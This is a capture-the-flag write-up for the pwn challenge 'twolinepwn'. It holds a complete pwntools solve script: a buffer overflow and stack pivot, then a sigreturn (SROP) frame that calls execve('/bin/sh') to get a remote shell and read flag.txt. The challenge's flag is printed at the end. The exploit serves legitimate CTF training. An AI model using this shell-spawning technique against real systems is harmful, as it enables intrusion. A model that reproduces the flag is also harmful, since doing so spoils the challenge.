# twolinepwn

| | |
|---|---|
| **Category** | Pwn |
| **Difficulty** | Medium |
| **Author** | Water (shuizhuimiaoman) |
| **Phase** | Wave 2 |

**Challenge Description:**

> this challenge is literally two lines long, go solve

---

## Solve script

```python
from pwn import *
from pathlib import Path

solution_dir = Path(__file__).resolve().parent
elf = context.binary = ELF(str(solution_dir / 'main_patched'))
libc = ELF(str(solution_dir / 'libc.so.6'), checksec=False)
ld = ELF(str(solution_dir / 'ld-linux-x86-64.so.2'), checksec=False)

context.log_level = 'debug'
context.terminal = 'kitty'

# p = process()
p = remote(args.HOST or 'localhost', int(args.PORT or 1337))

# gdb.attach(p)

sl = lambda d: p.sendline(d)
sla = lambda r, d: p.sendlineafter(r, d)
sa = lambda r, d: p.sendafter(r,d)
s = lambda d: p.send(d)
r = lambda d: p.recv(d)
ru = lambda d: p.recvuntil(d)
rl = lambda: p.recvline()
ua = lambda d: u64(d.ljust(8, b'\x00'))

syscall = 0x0000000000401143

payload = b'A'*0x10
payload += p64(0x404200)
payload += p64(elf.sym.main+8)

s(payload)
sleep(0.3)

payload = b'A'*0x18
payload += p64(elf.plt.read)
payload += p64(syscall)

frame = SigreturnFrame()
frame.rax = 0x3b
frame.rdi = 0x4041f0
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall

payload += bytes(frame)

s(payload)
sleep(0.3)
s(b'/bin/sh\0'+b'A'*7)

if args.VERIFY:
    p.sendline(b'cat flag.txt')
    print(p.recvall(timeout=3).decode(errors='replace'))
else:
    p.interactive()
```

## Flag

```text
GCTF26{ropper_ropper_ropper_ropper_junior_double_triple_ropper}
```
